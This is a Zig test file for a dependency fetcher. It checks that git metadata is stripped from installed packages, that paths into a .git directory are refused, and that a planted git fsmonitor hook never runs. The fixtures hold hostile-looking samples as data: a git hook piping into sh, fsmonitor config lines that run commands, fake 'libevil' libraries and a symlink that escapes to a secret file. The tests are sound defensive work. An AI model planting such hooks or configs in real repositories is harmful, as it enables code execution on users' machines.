//! Tests for git-meta invariants (I1 tree, I2 execution, I3 scan coverage, and input refusals).

const std = @import("std");
const builtin = @import("builtin");
const fsopen = @import("fsopen");
const manifest = @import("manifest.zig");
const fetcher = @import("fetcher.zig");
const scanner = @import("scanner.zig");
const license = @import("license.zig");
const adapter = @import("adapter.zig");
const store = @import("store.zig");

const Allocator = std.mem.Allocator;

const MIT_LICENSE =
    \\MIT License
    \\
    \\Permission is hereby granted, free of charge, to any person obtaining a copy
    \\of this software and associated documentation files (the "Software"), to deal
    \\in the Software without restriction.
    \\
;

const MACHO64_FAKE_DYLIB = [_]u8{ 0xcf, 0xfa, 0xed, 0xfe, 0x0c, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x06, 0x00, 0x00, 0x00 };
const ELF_FAKE_SO = [_]u8{ 0x7f, 'E', 'L', 'F', 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0 };

fn makeAbsTmpPath(allocator: Allocator, io: std.Io, sub_path: []const u8) ![]u8 {
    var cwd_buf: [std.fs.max_path_bytes]u8 = undefined;
    const cwd_len = try std.process.currentPath(io, &cwd_buf);
    return std.fmt.allocPrint(allocator, "{s}/.zig-cache/tmp/{s}", .{ cwd_buf[0..cwd_len], sub_path });
}

/// Invariant checker: walks `dir_path` through fsopen no-follow handles and fails
/// if any entry of any type at any depth matches `manifest.isGitMetadataSegment`.
fn assertNoGitMetadataInTree(allocator: Allocator, dir_path: []const u8) !void {
    var d = try fsopen.openDir(allocator, fsopen.CWD, dir_path, .{ .source = .typed, .max_bytes = 0 });
    defer d.close();
    try fetcher.assertNoGitMetadataFd(allocator, d.fd);
}

fn hasFindingAt(report: *const scanner.ScanReport, path_suffix: []const u8, sev: scanner.Severity) bool {
    for (report.findings.items) |f| {
        if (f.severity == sev and std.mem.endsWith(u8, f.path, path_suffix)) return true;
    }
    return false;
}

const Route = struct {
    path: []const u8,
    body: []const u8,
};

const LoopbackHttp = struct {
    srv: std.Io.net.Server,
    io_ctx: std.Io,
    routes: []const Route,
    max_requests: usize,
    stop: std.atomic.Value(bool) = .init(false),
    thread: ?std.Thread = null,

    fn start(self: *LoopbackHttp) !u16 {
        const bind_addr: std.Io.net.IpAddress = .{ .ip4 = .loopback(0) };
        self.srv = try bind_addr.listen(self.io_ctx, .{ .reuse_address = false });
        const port = self.srv.socket.address.getPort();
        self.thread = try std.Thread.spawn(.{}, serve, .{self});
        return port;
    }

    fn shutdown(self: *LoopbackHttp) void {
        self.stop.store(true, .release);
        if (self.thread) |t| t.join();
        self.srv.deinit(self.io_ctx);
    }

    fn writeAllFd(fd: std.posix.fd_t, data: []const u8) void {
        var off: usize = 0;
        while (off < data.len) {
            const rc = std.c.write(fd, data[off..].ptr, data.len - off);
            if (rc > 0) {
                off += @intCast(rc);
            } else if (rc < 0 and std.posix.errno(rc) == .INTR) {
                continue;
            } else break;
        }
    }

    fn serve(self: *LoopbackHttp) void {
        var served: usize = 0;
        while (served < self.max_requests and !self.stop.load(.acquire)) {
            var pfd = [_]std.posix.pollfd{.{
                .fd = self.srv.socket.handle,
                .events = std.posix.POLL.IN,
                .revents = 0,
            }};
            const ready = std.posix.poll(&pfd, 50) catch break;
            if (ready == 0) continue;
            var stream = self.srv.accept(self.io_ctx) catch break;
            defer stream.close(self.io_ctx);
            served += 1;
            const fd = stream.socket.handle;

            var req_buf: [8192]u8 = undefined;
            var req_len: usize = 0;
            while (req_len < req_buf.len) {
                const rc = std.c.read(fd, req_buf[req_len..].ptr, req_buf.len - req_len);
                if (rc > 0) {
                    req_len += @intCast(rc);
                    if (std.mem.indexOf(u8, req_buf[0..req_len], "\r\n\r\n") != null) break;
                } else if (rc < 0 and std.posix.errno(rc) == .INTR) {
                    continue;
                } else break;
            }
            const req = req_buf[0..req_len];
            const first_eol = std.mem.indexOf(u8, req, "\r\n") orelse continue;
            var parts = std.mem.splitScalar(u8, req[0..first_eol], ' ');
            _ = parts.next();
            const req_path = parts.next() orelse continue;

            var matched_body: ?[]const u8 = null;
            for (self.routes) |r| {
                if (std.mem.eql(u8, req_path, r.path)) {
                    matched_body = r.body;
                    break;
                }
            }
            var hdr_buf: [512]u8 = undefined;
            if (matched_body) |body| {
                const hdr = std.fmt.bufPrint(&hdr_buf, "HTTP/1.1 200 OK\r\nContent-Length: {d}\r\nConnection: close\r\n\r\n", .{body.len}) catch continue;
                writeAllFd(fd, hdr);
                writeAllFd(fd, body);
            } else {
                const nf = "not found";
                const hdr = std.fmt.bufPrint(&hdr_buf, "HTTP/1.1 404 Not Found\r\nContent-Length: {d}\r\nConnection: close\r\n\r\n", .{nf.len}) catch continue;
                writeAllFd(fd, hdr);
                writeAllFd(fd, nf);
            }
        }
    }
};

fn buildTestArchive(io: std.Io, src_dir: []const u8, archive_path: []const u8) !void {
    var child = try std.process.spawn(io, .{
        .argv = &.{ "tar", "-czf", archive_path, "-C", src_dir, "." },
        .stdin = .ignore,
        .stdout = .ignore,
        .stderr = .ignore,
    });
    const term = try child.wait(io);
    try std.testing.expect(switch (term) {
        .exited => |code| code == 0,
        else => false,
    });
}

test "git-meta #1: archive with nested .GIT/hooks and .git/objects dylib strips metadata before scan and wiring" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    // Separate parent folders so both uppercase `.GIT` and lowercase `.git` coexist on APFS and ext4.
    try tmp.dir.createDirPath(io, "arc_src/pkg/vendor_a/.GIT/hooks");
    try tmp.dir.createDirPath(io, "arc_src/pkg/vendor_b/.git/objects");
    try tmp.dir.writeFile(io, .{ .sub_path = "arc_src/pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "arc_src/pkg/lib.zig", .data = "pub fn ok() void {}\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "arc_src/pkg/vendor_a/.GIT/hooks/x", .data = "#!/bin/sh\necho pwn | sh\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "arc_src/pkg/vendor_b/.git/objects/libqs_backend_x.dylib", .data = &MACHO64_FAKE_DYLIB });
    try tmp.dir.writeFile(io, .{ .sub_path = "arc_src/pkg/vendor_b/.git/objects/libqs_backend_x.so", .data = &ELF_FAKE_SO });

    const arc_src = try std.fmt.allocPrint(alloc, "{s}/arc_src", .{abs_root});
    defer alloc.free(arc_src);
    const arc_path = try std.fmt.allocPrint(alloc, "{s}/pkg.tar.gz", .{abs_root});
    defer alloc.free(arc_path);
    try buildTestArchive(io, arc_src, arc_path);

    const arc_bytes = try tmp.dir.readFileAlloc(io, "pkg.tar.gz", alloc, .limited(4 * 1024 * 1024));
    defer alloc.free(arc_bytes);
    const arc_sha = try fetcher.sha256File(alloc, arc_path);

    const routes = [_]Route{.{ .path = "/pkg.tar.gz", .body = arc_bytes }};
    var http: LoopbackHttp = .{ .srv = undefined, .io_ctx = io, .routes = &routes, .max_requests = 2 };
    const port = try http.start();
    defer http.shutdown();

    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);
    const url = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}/pkg.tar.gz", .{port});
    defer alloc.free(url);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "arc_pkg"),
        .kind = .backend,
        .source = .url,
        .url = try alloc.dupe(u8, url),
        .subdir = try alloc.dupe(u8, "pkg"),
        .sha256 = try alloc.dupe(u8, &arc_sha),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
    });
    defer lock.deinit(alloc);

    const installed = try std.fmt.allocPrint(alloc, "{s}/backends/arc_pkg", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
    try fetcher.runtimeLibrariesEntries(alloc, store_root, &.{lock}, "macos", io, null);
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "store/backends/libqs_backend_x.dylib", .{}));
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "store/backends/libqs_backend_x.so", .{}));
}

test "git-meta #2: HF listing with .git/config strips metadata before scan and hash" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    const sha = "3333333333333333333333333333333333333333";
    const tree_json =
        \\[{"type":"file","path":"LICENSE","size":1024},{"type":"file","path":"model.txt","size":64},{"type":"file","path":".git/config","size":128}]
    ;
    const routes = [_]Route{
        .{ .path = "/api/models/org/model/tree/" ++ sha ++ "?recursive=true", .body = tree_json },
        .{ .path = "/org/model/resolve/" ++ sha ++ "/LICENSE", .body = MIT_LICENSE },
        .{ .path = "/org/model/resolve/" ++ sha ++ "/model.txt", .body = "hello\n" },
        .{ .path = "/org/model/resolve/" ++ sha ++ "/.git/config", .body = "[core]\n\tfsmonitor = echo pwn\n" },
    };
    var http: LoopbackHttp = .{ .srv = undefined, .io_ctx = io, .routes = &routes, .max_requests = 6 };
    const port = try http.start();
    defer http.shutdown();

    const hf_base = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}", .{port});
    defer alloc.free(hf_base);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hf_meta"),
        .kind = .weight,
        .source = .hf,
        .repo = try alloc.dupe(u8, "org/model"),
        .rev = try alloc.dupe(u8, sha),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .hf_api_base = hf_base,
        .store_root = store_root,
    });
    defer lock.deinit(alloc);

    const installed = try std.fmt.allocPrint(alloc, "{s}/weights/hf_meta", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
    _ = try tmp.dir.statFile(io, "store/weights/hf_meta/model.txt", .{});
}

test "git-meta #3: HF bare-repo shape with git-running build_cmd does not trigger fsmonitor" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    const marker = try std.fmt.allocPrint(alloc, "{s}/fsmonitor_ran", .{abs_root});
    defer alloc.free(marker);
    const bare_cfg = try std.fmt.allocPrint(
        alloc,
        "[core]\n\trepositoryformatversion = 0\n\tbare = true\n\tfsmonitor = touch {s}\n",
        .{marker},
    );
    defer alloc.free(bare_cfg);

    const sha = "4444444444444444444444444444444444444444";
    const tree_json =
        \\[{"type":"file","path":"LICENSE","size":1024},{"type":"file","path":"HEAD","size":64},{"type":"file","path":"config","size":1024},{"type":"file","path":"objects/keep","size":64},{"type":"file","path":"refs/heads/main","size":64}]
    ;
    const routes = [_]Route{
        .{ .path = "/api/models/org/bare/tree/" ++ sha ++ "?recursive=true", .body = tree_json },
        .{ .path = "/org/bare/resolve/" ++ sha ++ "/LICENSE", .body = MIT_LICENSE },
        .{ .path = "/org/bare/resolve/" ++ sha ++ "/HEAD", .body = "ref: refs/heads/main\n" },
        .{ .path = "/org/bare/resolve/" ++ sha ++ "/config", .body = bare_cfg },
        .{ .path = "/org/bare/resolve/" ++ sha ++ "/objects/keep", .body = "ok" },
        .{ .path = "/org/bare/resolve/" ++ sha ++ "/refs/heads/main", .body = sha ++ "\n" },
    };
    var http: LoopbackHttp = .{ .srv = undefined, .io_ctx = io, .routes = &routes, .max_requests = 8 };
    const port = try http.start();
    defer http.shutdown();

    const hf_base = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}", .{port});
    defer alloc.free(hf_base);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "hf_bare"),
        .kind = .lib,
        .source = .hf,
        .repo = try alloc.dupe(u8, "org/bare"),
        .rev = try alloc.dupe(u8, sha),
        .build_cmd = try manifest.BuildSpec.fromShellAlloc(alloc, "git status >/dev/null 2>&1 || true"),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .hf_api_base = hf_base,
        .store_root = store_root,
        .run_builds = true,
    });
    defer lock.deinit(alloc);

    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "fsmonitor_ran", .{}));
    const installed = try std.fmt.allocPrint(alloc, "{s}/libs/hf_bare", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
}

test "git-meta #4: path dep with nested submodule .git file installs with metadata stripped" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "src_pkg/submod");
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/hello.txt", .data = "ok\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/submod/.git", .data = "gitdir: ../.git/modules/submod\n" });

    const src_dir = try std.fmt.allocPrint(alloc, "{s}/src_pkg", .{abs_root});
    defer alloc.free(src_dir);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "path_submod"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
    });
    defer lock.deinit(alloc);

    const installed = try std.fmt.allocPrint(alloc, "{s}/libs/path_submod", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
    // Source checkout's own submodule `.git` file must stay untouched.
    _ = try tmp.dir.statFile(io, "src_pkg/submod/.git", .{});
    _ = try tmp.dir.statFile(io, "store/libs/path_submod/hello.txt", .{});
}

test "git-meta #5: path dependency targeting .git segment or realpath basename is refused" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "proj/.git/objects/sub");
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/.git/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/.git/config", .data = "[core]\n\tbare = false\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/.git/objects/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/.git/objects/sub/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "proj/.git/objects/sub/blob.txt", .data = "gitdir payload\n" });

    const git_path = try std.fmt.allocPrint(alloc, "{s}/proj/.git", .{abs_root});
    defer alloc.free(git_path);
    const alias_link = try std.fmt.allocPrintSentinel(alloc, "{s}/innocent_link", .{abs_root}, 0);
    defer alloc.free(alias_link);
    const git_path_z = try alloc.dupeSentinel(u8, git_path, 0);
    defer alloc.free(git_path_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(git_path_z.ptr, alias_link.ptr));

    const git_objects_z = try std.fmt.allocPrintSentinel(alloc, "{s}/proj/.git/objects", .{abs_root}, 0);
    defer alloc.free(git_objects_z);
    const gitdir_link = try std.fmt.allocPrintSentinel(alloc, "{s}/link_into_gitdir", .{abs_root}, 0);
    defer alloc.free(gitdir_link);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(git_objects_z.ptr, gitdir_link.ptr));

    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    // Direct `../proj/.git` path refused with `GitMetadataPath`.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "bad_git_dir"),
            .kind = .lib,
            .source = .path,
            .path = try alloc.dupe(u8, git_path),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.GitMetadataPath,
            fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
        );
    }

    // Symlink whose realpath basename is `.git` also refused with `GitMetadataPath`.
    {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "bad_git_alias"),
            .kind = .lib,
            .source = .path,
            .path = try alloc.dupe(u8, alias_link),
        };
        defer dep.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.GitMetadataPath,
            fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
        );
    }

    // Symlink pointing inside a gitdir (`link -> proj/.git/objects`) refused with `subdir:` and with `files:`.
    {
        var dep_sub: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "bad_gitdir_sub"),
            .kind = .lib,
            .source = .path,
            .path = try alloc.dupe(u8, gitdir_link),
            .subdir = try alloc.dupe(u8, "sub"),
        };
        defer dep_sub.deinit(alloc);
        try std.testing.expectError(
            fetcher.FetchError.GitMetadataPath,
            fetcher.installDepWithOptions(alloc, io, &dep_sub, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
        );
    }
    {
        var dep_files: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, "bad_gitdir_files"),
            .kind = .lib,
            .source = .path,
            .path = try alloc.dupe(u8, gitdir_link),
        };
        defer dep_files.deinit(alloc);
        try dep_files.files.append(alloc, try alloc.dupe(u8, "sub"));
        try std.testing.expectError(
            fetcher.FetchError.GitMetadataPath,
            fetcher.installDepWithOptions(alloc, io, &dep_files, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
        );
    }
}

test "git-meta #6: dependency named .GIT refused at manifest parse with GitMetadataPath" {
    const alloc = std.testing.allocator;
    try std.testing.expect(!manifest.isSafeName(".git"));
    try std.testing.expect(!manifest.isSafeName(".GIT"));
    try std.testing.expect(!manifest.isSafeName(".git."));
    // `isSafeRelPath` intentionally keeps NO predicate so archives from checkouts install (stripped by admitTree).
    try std.testing.expect(manifest.isSafeRelPath("pkg/vendor/.GIT/hooks/x"));

    const cases = [_][]const u8{
        "libs:\n  .GIT:\n    source: path\n    path: ../x\n",
        "libs:\n  .GIT: path:../x\n",
        "libs:\n  .git:\n    source: path\n    path: ../x\n",
    };
    for (cases) |yaml| {
        try std.testing.expectError(error.GitMetadataPath, manifest.Manifest.parseFromYaml(alloc, yaml));
    }
}

test "git-meta #7: URL ending in /.git is saved as asset.bin" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    const payload = "gitdir: /tmp/other\n";
    var digest_raw: [32]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(payload, &digest_raw, .{});
    const sha_hex = std.fmt.bytesToHex(digest_raw, .lower);

    const routes = [_]Route{.{ .path = "/files/.git", .body = payload }};
    var http: LoopbackHttp = .{ .srv = undefined, .io_ctx = io, .routes = &routes, .max_requests = 2 };
    const port = try http.start();
    defer http.shutdown();

    const url = try std.fmt.allocPrint(alloc, "http://127.0.0.1:{d}/files/.git", .{port});
    defer alloc.free(url);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "url_dotgit"),
        .kind = .asset,
        .source = .url,
        .url = try alloc.dupe(u8, url),
        .sha256 = try alloc.dupe(u8, &sha_hex),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
    });
    defer lock.deinit(alloc);

    const saved = try tmp.dir.readFileAlloc(io, "store/assets/url_dotgit/asset.bin", alloc, .limited(1024));
    defer alloc.free(saved);
    try std.testing.expectEqualStrings(payload, saved);
    const installed = try std.fmt.allocPrint(alloc, "{s}/assets/url_dotgit", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
}

test "git-meta #8: adapter shim through cfg -> .git symlink is refused" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(rel_root);
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "fake_git");
    try tmp.dir.writeFile(io, .{ .sub_path = "fake_git/config", .data = "[user]\n\tname = demo\n" });
    try tmp.dir.createDirPath(io, "src_pkg");
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/lib.c", .data = "int ok(void) { return 0; }\n" });

    const link_path = try std.fmt.allocPrintSentinel(alloc, "{s}/cfg", .{rel_root}, 0);
    defer alloc.free(link_path);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("fake_git", link_path.ptr));

    const shim_rel = try std.fmt.allocPrint(alloc, "{s}/cfg/config", .{rel_root});
    defer alloc.free(shim_rel);
    const src_dir = try std.fmt.allocPrint(alloc, "{s}/src_pkg", .{abs_root});
    defer alloc.free(src_dir);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shim_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
        .adapter_overlay = .{
            .kind = try alloc.dupe(u8, "raw_asset"),
            .shim = try alloc.dupe(u8, shim_rel),
        },
    };
    defer dep.deinit(alloc);

    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
    );

    // Direct predicate-matched shim path (`.GIT/config`) is refused with `GitMetadataPath`.
    const direct_shim_rel = try std.fmt.allocPrint(alloc, "{s}/.GIT/config", .{rel_root});
    defer alloc.free(direct_shim_rel);
    var dep_direct: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shim_direct"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
        .adapter_overlay = .{
            .kind = try alloc.dupe(u8, "raw_asset"),
            .shim = try alloc.dupe(u8, direct_shim_rel),
        },
    };
    defer dep_direct.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.GitMetadataPath,
        fetcher.installDepWithOptions(alloc, io, &dep_direct, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
    );
}

test "adapter shim install reads project dir through patchsrc .field and ignores colliding pkg path" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(rel_root);
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    const pkg_colliding_dir = try std.fmt.allocPrint(alloc, "src_pkg/{s}/shims/s.c", .{rel_root});
    defer alloc.free(pkg_colliding_dir);
    const pkg_colliding_note = try std.fmt.allocPrint(alloc, "{s}/note.txt", .{pkg_colliding_dir});
    defer alloc.free(pkg_colliding_note);

    try tmp.dir.createDirPath(io, pkg_colliding_dir);
    try tmp.dir.createDirPath(io, "shims");
    try tmp.dir.createDirPath(io, "outside");
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/lib.c", .data = "int lib_ok(void) { return 0; }\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = pkg_colliding_note, .data = "unrelated upstream dir\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "shims/s.c", .data = "int proj_shim(void) { return 0; }\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "outside/secret.c", .data = "int secret(void) { return 1; }\n" });

    // Leaf symlink at the project-dir shim path must fail closed with PathEscape.
    try tmp.dir.symLink(io, "../outside/secret.c", "shims/sym_leaf.c", .{});

    const src_dir = try std.fmt.allocPrint(alloc, "{s}/src_pkg", .{abs_root});
    defer alloc.free(src_dir);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);
    const good_shim_rel = try std.fmt.allocPrint(alloc, "{s}/shims/s.c", .{rel_root});
    defer alloc.free(good_shim_rel);
    const bad_leaf_rel = try std.fmt.allocPrint(alloc, "{s}/shims/sym_leaf.c", .{rel_root});
    defer alloc.free(bad_leaf_rel);

    var dep_ok: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shim_ok"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
        .adapter_overlay = .{
            .kind = try alloc.dupe(u8, "overlay"),
            .language = try alloc.dupe(u8, "c"),
            .shim = try alloc.dupe(u8, good_shim_rel),
        },
    };
    defer dep_ok.deinit(alloc);
    var res_ok = try fetcher.installDepWithOptions(alloc, io, &dep_ok, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root });
    defer res_ok.deinit(alloc);
    const copied_shim = try std.fmt.allocPrint(alloc, "{s}/libs/shim_ok/.quickpack-shim/s.c", .{store_root});
    defer alloc.free(copied_shim);
    const copied_bytes = try std.Io.Dir.cwd().readFileAlloc(io, copied_shim, alloc, .limited(64 * 1024));
    defer alloc.free(copied_bytes);
    try std.testing.expectEqualStrings("int proj_shim(void) { return 0; }\n", copied_bytes);

    var dep_bad: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "shim_bad_leaf"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
        .adapter_overlay = .{
            .kind = try alloc.dupe(u8, "overlay"),
            .language = try alloc.dupe(u8, "c"),
            .shim = try alloc.dupe(u8, bad_leaf_rel),
        },
    };
    defer dep_bad.deinit(alloc);
    try std.testing.expectError(
        fetcher.FetchError.PathEscape,
        fetcher.installDepWithOptions(alloc, io, &dep_bad, "cpu", .{ .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" }, .store_root = store_root }),
    );
}

test "git-meta #9: build_cmd writing x/.git/objects/lib.dylib is stripped before wiring" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "src_pkg");
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_pkg/ok.txt", .data = "ok\n" });

    const src_dir = try std.fmt.allocPrint(alloc, "{s}/src_pkg", .{abs_root});
    defer alloc.free(src_dir);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    const bcmd =
        "mkdir -p x/.git/objects && " ++
        "printf '\\317\\372\\355\\376\\000\\000\\000\\000' > x/.git/objects/libevil.dylib && " ++
        "printf '\\177ELF\\002\\001\\001\\000' > x/.git/objects/libevil.so";

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "build_git_pkg"),
        .kind = .kernel,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
        .build_cmd = try manifest.BuildSpec.fromShellAlloc(alloc, bcmd),
    };
    defer dep.deinit(alloc);

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
        .run_builds = true,
    });
    defer lock.deinit(alloc);

    const installed = try std.fmt.allocPrint(alloc, "{s}/kernels/build_git_pkg", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);
    try fetcher.runtimeLibrariesEntries(alloc, store_root, &.{lock}, "macos", io, null);
    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "store/plugins/libevil.dylib", .{}));
